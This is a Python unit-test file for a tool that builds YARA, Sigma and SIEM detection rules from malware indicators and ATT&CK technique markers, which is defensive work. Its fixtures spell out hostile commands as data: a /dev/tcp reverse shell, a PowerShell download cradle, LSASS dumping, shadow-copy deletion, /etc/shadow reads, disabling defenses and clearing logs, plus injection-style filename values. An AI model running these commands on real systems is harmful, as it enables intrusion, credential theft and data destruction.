"""Unit coverage for the IOC-pinned detection-pack builder.

What these guard
================
The detection pack hands real, downloadable rules to security analysts. The
non-negotiable invariant is: **we never ship a rule we didn't validate.**

* YARA artifacts MUST compile with the live yara-python engine.
* Sigma artifacts MUST round-trip through PyYAML and carry the required
  structural keys.
* Rules are emitted ONLY for suspicious / malicious verdicts — a clean or
  unknown file must produce an empty, ``available=False`` pack (emitting
  "block these" artifacts for a clean file is a trust-killer).
* Adversarial IOC / filename values (quotes, backslashes, shell metachars)
  must not break compilation or escape the rule grammar.
"""

from __future__ import annotations

from datetime import UTC, datetime

import pytest
import yaml

from verdict_api.detections import build_detection_pack
from verdict_api.detections.reference import ALLOWED_LICENSES
from verdict_api.detections.validate import validate_sigma, validate_yara
from verdict_api.schemas.analysis import (
    AnalysisResult,
    FileType,
    IocBundle,
    LlmVerdict,
    PeInfo,
    StringHit,
)

yara = pytest.importorskip("yara")  # validation is engine-backed; skip if absent


# --------------------------------------------------------------------------- #
# Builders for test fixtures                                                  #
# --------------------------------------------------------------------------- #


def _result(
    *,
    label: str | None = "likely_malicious",
    confidence: float = 0.91,
    sha256: str = "a" * 64,
    filename: str | None = "sample.bin",
    iocs: IocBundle | None = None,
    strings: list[str] | None = None,
    pe: PeInfo | None = None,
) -> AnalysisResult:
    verdict = (
        LlmVerdict(label=label, confidence=confidence, summary="t")
        if label is not None
        else None
    )
    return AnalysisResult(
        sha256=sha256,
        size_bytes=100,
        filename=filename,
        received_at=datetime.now(UTC),
        file_type=FileType(detected="pe", magic_hex="4d5a", confidence="certain"),
        iocs=iocs or IocBundle(),
        verdict=verdict,
        latency_ms=1,
        strings=[StringHit(value=v, offset=i) for i, v in enumerate(strings or [])],
        pe=pe,
    )


def _rich_iocs() -> IocBundle:
    return IocBundle(
        urls=["http://payload.example.com/a.ps1", "http://stage2.example.net/x.bin"],
        domains=["evil.example.com", "c2-node.example.net"],
        ipv4=["203.0.113.45"],
        ipv6=["2001:db8::1"],
        emails=["operator@example.com"],
        hashes=[
            "44d88612fea8a8f36de82e1278abb02f",  # md5
            "da39a3ee5e6b4b0d3255bfef95601890afd80709",  # sha1
            "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f",  # sha256
        ],
    )


# --------------------------------------------------------------------------- #
# Positive case — a malicious verdict with rich IOCs                          #
# --------------------------------------------------------------------------- #


def test_malicious_emits_all_five_formats_and_they_validate():
    pack = build_detection_pack(_result(iocs=_rich_iocs()))

    assert pack.available is True
    assert pack.verdict == "likely_malicious"
    formats = {r.format for r in pack.rules}
    assert formats == {"yara", "sigma", "spl", "kql", "sentinel"}

    by_fmt = {r.format: r for r in pack.rules}
    # The two engine-backed artifacts must independently validate.
    yara.compile(source=by_fmt["yara"].content)  # raises on failure
    assert by_fmt["yara"].validation == "compiled"
    docs = list(yaml.safe_load_all(by_fmt["sigma"].content))
    assert docs and docs[0]["detection"]["condition"] == "1 of selection_*"
    assert by_fmt["sigma"].validation == "parsed"

    # File hash present in every artifact.
    for r in pack.rules:
        assert pack.sha256 in r.content or pack.sha256[:8] in r.filename


def test_yara_condition_pins_file_hash_and_strings():
    pack = build_detection_pack(_result(iocs=_rich_iocs()))
    yara_rule = next(r for r in pack.rules if r.format == "yara")
    assert 'hash.sha256(0, filesize) ==' in yara_rule.content
    assert "or any of them" in yara_rule.content
    # network indicators landed as strings
    assert "payload.example.com" in yara_rule.content


def test_sigma_has_network_selections_only():
    pack = build_detection_pack(_result(iocs=_rich_iocs()))
    sigma = next(r for r in pack.rules if r.format == "sigma")
    doc = list(yaml.safe_load_all(sigma.content))[0]
    sels = [k for k in doc["detection"] if k != "condition"]
    assert "selection_url" in sels
    assert "selection_domain" in sels
    assert "selection_dst_ip" in sels


def test_siem_queries_carry_typed_hash_fields():
    pack = build_detection_pack(_result(iocs=_rich_iocs()))
    kql = next(r for r in pack.rules if r.format == "kql").content
    assert "file.hash.sha256:" in kql
    assert "file.hash.md5:" in kql
    assert "file.hash.sha1:" in kql
    sentinel = next(r for r in pack.rules if r.format == "sentinel").content
    assert "union isfuzzy=true" in sentinel
    assert "SHA256 in~ (IoCHashes)" in sentinel
    spl = next(r for r in pack.rules if r.format == "spl").content
    assert spl.lstrip().startswith("```")  # SPL comment header


# --------------------------------------------------------------------------- #
# Negative case — clean / unknown / no-verdict produce nothing               #
# --------------------------------------------------------------------------- #


@pytest.mark.parametrize("label", ["clean", "unknown", None])
def test_non_detectable_verdict_yields_empty_pack(label):
    pack = build_detection_pack(_result(label=label, iocs=_rich_iocs()))
    assert pack.available is False
    assert pack.rules == []
    assert pack.reason  # explains why
    # We must NOT leak "block these" artifacts for a clean file.


# --------------------------------------------------------------------------- #
# Boundary cases                                                              #
# --------------------------------------------------------------------------- #


def test_malicious_with_no_iocs_still_emits_hash_only_rules():
    """A malicious sample with zero extracted IOCs must still yield a valid
    hash-anchored YARA rule (no strings section) plus the SIEM hash queries.
    Sigma is correctly skipped — it has no network indicator to match."""
    pack = build_detection_pack(_result(iocs=IocBundle()))
    assert pack.available is True
    formats = {r.format for r in pack.rules}
    assert "yara" in formats
    assert "sigma" not in formats  # no network IOC → no Sigma
    assert {"spl", "kql", "sentinel"} <= formats

    yara_rule = next(r for r in pack.rules if r.format == "yara")
    yara.compile(source=yara_rule.content)  # hash-only rule must still compile
    assert "strings:" not in yara_rule.content
    assert "or any of them" not in yara_rule.content


def test_adversarial_ioc_values_do_not_break_compilation():
    """IOC / filename values carrying quotes, backslashes and YARA/Kusto
    metacharacters must be escaped so the artifacts still validate."""
    nasty = IocBundle(
        urls=['http://evil.test/" or true or "', "http://b\\ack\\slash.test/x"],
        domains=['quote".example.com'],
        hashes=["44d88612fea8a8f36de82e1278abb02f"],
    )
    pack = build_detection_pack(_result(filename='a"; DROP TABLE x;--\\.exe', iocs=nasty))
    assert pack.available is True
    yara_rule = next(r for r in pack.rules if r.format == "yara")
    yara.compile(source=yara_rule.content)  # must not raise
    sigma = next(r for r in pack.rules if r.format == "sigma")
    assert validate_sigma(sigma.content) is True


def test_ioc_buckets_are_capped():
    """A pathological sample with thousands of IOCs must not produce an
    unbounded rule — each bucket is capped."""
    many_domains = [f"d{i}.example.com" for i in range(500)]
    pack = build_detection_pack(_result(iocs=IocBundle(domains=many_domains)))
    sigma = next(r for r in pack.rules if r.format == "sigma")
    doc = list(yaml.safe_load_all(sigma.content))[0]
    assert len(doc["detection"]["selection_domain"]["c-uri|contains"]) == 128


def test_control_chars_and_dupes_are_dropped():
    pack = build_detection_pack(
        _result(
            iocs=IocBundle(
                domains=["evil.example.com", "evil.example.com", "bad\ninject.example.com"]
            )
        )
    )
    sigma = next(r for r in pack.rules if r.format == "sigma")
    doms = list(yaml.safe_load_all(sigma.content))[0]["detection"]["selection_domain"][
        "c-uri|contains"
    ]
    assert doms == ["evil.example.com"]  # dupe collapsed, newline-bearing dropped


# --------------------------------------------------------------------------- #
# Validators directly                                                         #
# --------------------------------------------------------------------------- #


def test_validate_yara_rejects_broken_source():
    assert validate_yara("rule broken { condition: }") is False
    assert validate_yara('rule ok { condition: true }') is True


def test_validate_sigma_rejects_malformed():
    assert validate_sigma("not: a: valid: sigma") is False
    assert validate_sigma("title: x\nlogsource: {}\n") is False  # no detection
    good = (
        "title: x\n"
        "logsource:\n  category: proxy\n"
        "detection:\n  sel:\n    a: [b]\n  condition: sel\n"
    )
    assert validate_sigma(good) is True


# --------------------------------------------------------------------------- #
# Behavioral / technique rules — reference-grounded (v3)                       #
# --------------------------------------------------------------------------- #
#
# v3 replaced the v2 flat single-token OR-matcher (its FP source) with REAL,
# vetted community rules selected by the ATT&CK technique the sample exhibits.
# The marker scan still decides WHICH techniques (safe by construction); the
# emitted rules are now verbatim corpus references — attributed, tiered,
# validated. These tests guard that contract.


def _behavioral_strings() -> list[str]:
    """Strings carrying catalogued ATT&CK technique markers."""
    return [
        "powershell.exe -enc aQBlAHgA...",  # T1059.001 (-enc)
        "IEX(New-Object Net.WebClient).DownloadString('http://x')",  # T1059.001 + T1105
        "rundll32 shell32.dll,Control_RunDLL",  # T1218.011 (a 'hunt' reference)
        "schtasks /create /tn persist /tr evil.exe",  # T1053.005
        "CreateRemoteThread into target",  # T1055
    ]


def test_no_behavioral_rules_when_no_markers():
    """A sample with IOCs but no technique markers emits IOC rules only —
    no behavioral rule should appear."""
    pack = build_detection_pack(_result(iocs=_rich_iocs()))
    kinds = {(r.format, r.kind) for r in pack.rules}
    assert all(k == "ioc" for _, k in kinds)
    assert not any(r.kind == "behavioral" for r in pack.rules)


def test_behavioral_rules_are_reference_grounded_and_attributed():
    """Every behavioral rule is a vetted corpus reference: attributed (licence
    requirement), tiered, validated, and carrying its ATT&CK technique."""
    pack = build_detection_pack(
        _result(iocs=_rich_iocs(), strings=_behavioral_strings())
    )
    behavioral = [r for r in pack.rules if r.kind == "behavioral"]
    assert behavioral  # markers were planted

    for r in behavioral:
        # Attribution is load-bearing — the DRL-1.1 / Apache-2.0 / MIT licences
        # we redistribute under all REQUIRE author + source. Dropping it is a
        # licence violation, so a non-pinned rule MUST carry a reference.
        assert r.generation_method in ("reference", "reference-adapted")
        assert r.references, f"{r.format} behavioral rule dropped attribution"
        ref = r.references[0]
        assert ref.source and ref.title
        assert ref.license in ALLOWED_LICENSES  # never ship a non-permissive rule
        # Tiering + provenance.
        assert r.confidence in ("high", "hunt")
        assert r.techniques and all(t.startswith("T1") for t in r.techniques)
        assert r.schema_note  # tuning / mapping caveat present

    # Engine-backed artifacts independently validate.
    for r in (x for x in behavioral if x.format == "sigma"):
        assert validate_sigma(r.content) is True
    for r in (x for x in behavioral if x.format == "yara"):
        yara.compile(source=r.content)  # raises on failure


def test_behavioral_covers_expected_techniques():
    """The planted markers map to the expected ATT&CK techniques, and each
    has at least one real reference rule attached."""
    pack = build_detection_pack(
        _result(iocs=_rich_iocs(), strings=_behavioral_strings())
    )
    behavioral = [r for r in pack.rules if r.kind == "behavioral"]
    covered = {t for r in behavioral for t in r.techniques}
    assert {"T1059.001", "T1105", "T1218.011", "T1053.005", "T1055"} <= covered


def test_behavioral_confidence_tiers_present_and_honest():
    """Tiering is real: a 'hunt' reference (rundll32 / T1218.011) is labelled
    hunt and never dressed up as a high-fidelity alerting rule, and at least
    one 'high' combination-logic reference is present."""
    pack = build_detection_pack(
        _result(iocs=_rich_iocs(), strings=_behavioral_strings())
    )
    behavioral = [r for r in pack.rules if r.kind == "behavioral"]
    tiers = {r.confidence for r in behavioral}
    assert "high" in tiers
    assert "hunt" in tiers
    # T1218.011 carries both a high Splunk ESCU rule and a Sigma rule curated as
    # a hunting lead — the weak single-signal Sigma reference must stay labelled
    # hunt, never dressed up as a high-fidelity alert.
    rundll = [r for r in behavioral if "T1218.011" in r.techniques]
    assert rundll, "expected a rundll32 (T1218.011) reference"
    sigma_rundll = [r for r in rundll if r.format == "sigma"]
    assert sigma_rundll and all(r.confidence == "hunt" for r in sigma_rundll)


def test_behavioral_rules_are_verbatim_never_file_bytes():
    """Safe-by-construction: behavioral rule bodies come from the vendored
    corpus, never the sample. An attacker-controlled marker string is never
    echoed into a rule."""
    nasty_marker = 'powershell.exe -enc "; DROP TABLE x; --'
    pack = build_detection_pack(_result(iocs=IocBundle(), strings=[nasty_marker]))
    behavioral = [r for r in pack.rules if r.kind == "behavioral"]
    assert behavioral  # -enc marker → T1059.001 references
    for r in behavioral:
        assert "DROP TABLE" not in r.content  # raw attacker bytes never echoed


def test_behavioral_yara_is_not_file_pinned():
    """A behavioral YARA reference matches a malware family/behaviour, not this
    sample — it must not pin the analysed file's SHA-256 (the IOC rule's job)."""
    pack = build_detection_pack(
        _result(iocs=_rich_iocs(), strings=_behavioral_strings())
    )
    ybs = [r for r in pack.rules if r.format == "yara" and r.kind == "behavioral"]
    assert ybs  # T1055 (CreateRemoteThread) pulls YARA references
    for yb in ybs:
        assert pack.sha256 not in yb.content


def test_behavioral_markers_from_pe_imports():
    """Markers can come from PE suspicious_imports, not just strings."""
    pe = PeInfo(suspicious_imports=["CreateRemoteThread", "VirtualAllocEx"])
    pack = build_detection_pack(_result(iocs=IocBundle(), pe=pe))
    behavioral = [r for r in pack.rules if r.kind == "behavioral"]
    assert behavioral
    assert all("T1055" in r.techniques for r in behavioral)


# --------------------------------------------------------------------------- #
# Observed techniques — the always-present behavioural picture, rule or not    #
# --------------------------------------------------------------------------- #


def test_observed_techniques_surface_every_detected_technique():
    """Every technique the marker scan detects appears in observed_techniques,
    carrying its name + the catalogue markers that matched (provenance)."""
    pack = build_detection_pack(
        _result(iocs=_rich_iocs(), strings=_behavioral_strings())
    )
    observed = {o.technique for o in pack.observed_techniques}
    # The planted Windows markers map to these covered techniques.
    assert {"T1059.001", "T1105", "T1218.011", "T1053.005", "T1055"} <= observed
    for o in pack.observed_techniques:
        assert o.name and o.markers  # never an empty advisory
        assert all(isinstance(m, str) and m for m in o.markers)


def test_observed_technique_has_reference_rule_flag_is_honest():
    """has_reference_rule must agree with reality: a covered technique that
    emitted a behavioral rule is flagged True; flag never lies."""
    pack = build_detection_pack(
        _result(iocs=_rich_iocs(), strings=_behavioral_strings())
    )
    rule_techniques = {t for r in pack.rules if r.kind == "behavioral" for t in r.techniques}
    for o in pack.observed_techniques:
        if o.has_reference_rule:
            assert o.technique in rule_techniques, (
                f"{o.technique} flagged has_reference_rule but emitted no rule"
            )
        else:
            assert o.technique not in rule_techniques, (
                f"{o.technique} emitted a rule but flagged has_reference_rule=False"
            )


def test_uncovered_linux_technique_is_observed_without_a_rule():
    """A Linux/syscall technique with NO vendored reference rule (e.g. T1055.008
    ptrace process injection — no licence-clean upstream rule was found) must
    still be surfaced as an observed technique flagged has_reference_rule=False,
    rather than vanishing. This is the whole point of the always-render indicator."""
    pack = build_detection_pack(
        _result(iocs=IocBundle(), strings=["ptrace(PTRACE_POKETEXT); process_vm_writev"])
    )
    by_id = {o.technique: o for o in pack.observed_techniques}
    assert "T1055.008" in by_id, "ptrace-injection technique was not observed"
    assert by_id["T1055.008"].has_reference_rule is False
    # No behavioral rule fired (no corpus coverage), but the pack is still
    # 'available' because we have an observed-technique advisory to show.
    assert not any(r.kind == "behavioral" for r in pack.rules)
    assert pack.available is True


def test_covered_linux_reverse_shell_emits_rule_and_is_flagged():
    """A Linux reverse-shell marker (T1059.004) both emits a real vetted rule
    AND is flagged has_reference_rule=True — the covered-technique happy path."""
    pack = build_detection_pack(
        _result(iocs=IocBundle(), strings=["bash -i >& /dev/tcp/203.0.113.9/4444 0>&1"])
    )
    by_id = {o.technique: o for o in pack.observed_techniques}
    assert "T1059.004" in by_id
    assert by_id["T1059.004"].has_reference_rule is True
    behavioral = [r for r in pack.rules if r.kind == "behavioral"]
    assert any("T1059.004" in r.techniques for r in behavioral)


def test_newly_covered_linux_techniques_emit_behavioral_rules():
    """The Linux corpus-expansion (2026-06) closed 12 techniques that used to
    surface only as hunt-lead advisories. Each must now emit a real vetted
    behavioral rule AND flag has_reference_rule=True — proving the gap closed
    end-to-end, not just in the corpus."""
    markers = [
        "crontab -e",                       # T1053.003 cron
        "systemctl enable evil.service",    # T1543.002 systemd
        "insmod /tmp/rootkit.ko",           # T1547.006 kernel module
        "export LD_PRELOAD=/tmp/x.so",      # T1574.006 dynamic linker
        "chmod 4755 /tmp/x; setuid(0)",     # T1548.001 setuid/setgid
        "vmsplice(); userfaultfd();",       # T1068 exploitation-for-privesc
        "history -c",                       # T1070.003 clear history
        "chattr -i /etc/passwd",            # T1222.002 file attributes
        "python -c 'import base64'",        # T1059.006 python
        "dd if=/proc/self/mem",             # T1055.009 proc memory
        "cat /etc/shadow",                  # T1003.008 credential files
        "mount /var/run/docker.sock",       # T1611 escape to host
    ]
    expected = {
        "T1053.003", "T1543.002", "T1547.006", "T1574.006", "T1548.001",
        "T1068", "T1070.003", "T1222.002", "T1059.006", "T1055.009",
        "T1003.008", "T1611",
    }
    pack = build_detection_pack(_result(iocs=IocBundle(), strings=markers))
    behavioral = [r for r in pack.rules if r.kind == "behavioral"]
    covered = {t for r in behavioral for t in r.techniques}
    missing = expected - covered
    assert not missing, f"newly-covered Linux techniques emitted no rule: {missing}"
    by_id = {o.technique: o for o in pack.observed_techniques}
    for tech in expected:
        assert by_id[tech].has_reference_rule is True, (
            f"{tech} has a vendored rule but was not flagged has_reference_rule"
        )


def test_newly_covered_windows_techniques_emit_behavioral_rules():
    """The Windows corpus-expansion (2026-06-19) added eight ATT&CK techniques,
    each with a vetted SigmaHQ reference. Every one must now emit a real
    behavioral rule AND flag has_reference_rule=True — proving the gap closed
    end-to-end (marker scan → reference lookup → emitted rule), not just in the
    corpus index."""
    markers = [
        "vssadmin delete shadows /all /quiet",          # T1490 inhibit recovery
        "rundll32 comsvcs.dll, MiniDump 624 out.dmp full",  # T1003.001 LSASS dump
        "net user svc P@ssw0rd /add",                   # T1136.001 create account
        "sc create evilsvc binPath= C:\\evil.exe",      # T1543.003 windows service
        "Set-MpPreference -DisableRealtimeMonitoring $true",  # T1685 disable tools
        "mstsc.exe /v:198.51.100.7",                    # T1021.001 RDP
        'net group "Domain Admins" /domain',            # T1087.001 account discovery
        "net view /all",                                # T1018 remote system discovery
    ]
    expected = {
        "T1490", "T1003.001", "T1136.001", "T1543.003",
        "T1685", "T1021.001", "T1087.001", "T1018",
    }
    pack = build_detection_pack(_result(iocs=IocBundle(), strings=markers))
    behavioral = [r for r in pack.rules if r.kind == "behavioral"]
    covered = {t for r in behavioral for t in r.techniques}
    missing = expected - covered
    assert not missing, f"newly-covered Windows techniques emitted no rule: {missing}"
    by_id = {o.technique: o for o in pack.observed_techniques}
    for tech in expected:
        assert by_id[tech].has_reference_rule is True, (
            f"{tech} has a vendored rule but was not flagged has_reference_rule"
        )


def test_newly_covered_impact_credaccess_macos_techniques_emit_behavioral_rules():
    """The 2026-06-19 16-rule reference-corpus expansion added ten more ATT&CK
    techniques spanning impact (ransomware/destruction), credential access
    (keylogging, browser creds), discovery, macOS execution/persistence, and
    defense-evasion (firewall/event-log). Each must emit a real behavioral rule
    AND flag has_reference_rule=True — proving the marker->reference->emit path
    closed end-to-end. ATT&CK IDs use current v18 numbering (T1686.x firewall,
    T1685.005 event-log clearing)."""
    markers = [
        "Oops, your files have been encrypted!",     # T1486 data encrypted for impact
        "GetAsyncKeyState(VK_RETURN)",               # T1056.001 keylogging
        "SELECT * FROM moz_logins",                  # T1555.003 browser credentials
        "whoami /all > out.txt",                     # T1033 system owner/user discovery
        "osascript -e 'do shell script'",            # T1059.002 AppleScript
        "launchctl load ~/Library/LaunchAgents/x.plist",  # T1543.001 launch agent
        "netsh advfirewall set allprofiles state off",    # T1686.003 disable firewall
        "wevtutil cl Security",                      # T1685.005 clear event logs
        "$pe = 'TVqQAAMAAAAEAAAA'",                  # T1027 base64-staged PE
        "sdelete -p 3 -s C:\\secret",                # T1485 data destruction
    ]
    expected = {
        "T1486", "T1056.001", "T1555.003", "T1033", "T1059.002",
        "T1543.001", "T1686.003", "T1685.005", "T1027", "T1485",
    }
    pack = build_detection_pack(_result(iocs=IocBundle(), strings=markers))
    behavioral = [r for r in pack.rules if r.kind == "behavioral"]
    covered = {t for r in behavioral for t in r.techniques}
    missing = expected - covered
    assert not missing, f"newly-covered techniques emitted no rule: {missing}"
    by_id = {o.technique: o for o in pack.observed_techniques}
    for tech in expected:
        assert by_id[tech].has_reference_rule is True, (
            f"{tech} has a vendored rule but was not flagged has_reference_rule"
        )


def test_no_markers_means_no_observed_techniques():
    """A sample with IOCs but zero technique markers has an empty
    observed_techniques list — we never invent a finding."""
    pack = build_detection_pack(_result(iocs=_rich_iocs()))
    assert pack.observed_techniques == []


# --------------------------------------------------------------------------- #
# Coverage strings — counts must reconcile with the report IOC table          #
# --------------------------------------------------------------------------- #


def test_ioc_rules_carry_honest_coverage():
    """Every IOC rule states exactly what it covers; the YARA rule includes
    the file SHA-256 while Sigma (network-only) does not."""
    pack = build_detection_pack(_result(iocs=_rich_iocs()))
    by_first = {}
    for r in pack.rules:
        by_first.setdefault((r.format, r.kind), r)

    yara_rule = by_first[("yara", "ioc")]
    assert yara_rule.coverage is not None
    assert "file SHA-256" in yara_rule.coverage

    sigma_rule = by_first[("sigma", "ioc")]
    assert sigma_rule.coverage is not None
    assert "file SHA-256" not in sigma_rule.coverage  # network-only
    assert "URL" in sigma_rule.coverage

    # SIEM rules count the file hash + embedded hashes, but NOT double-count the
    # file's own sha256 as an "embedded" hash.
    spl_rule = by_first[("spl", "ioc")]
    assert "file SHA-256" in spl_rule.coverage
    assert "embedded hash" in spl_rule.coverage
    assert spl_rule.schema_note is not None  # constructed → schema caveat


def test_siem_embedded_hash_count_excludes_file_hash():
    """_rich_iocs has 3 embedded hashes (md5+sha1+sha256). The SIEM coverage
    must say '3 embedded hashes', not 4 (the file's own sha256 is separate)."""
    pack = build_detection_pack(_result(iocs=_rich_iocs()))
    spl = next(r for r in pack.rules if r.format == "spl" and r.kind == "ioc")
    assert "3 embedded hashes" in spl.coverage
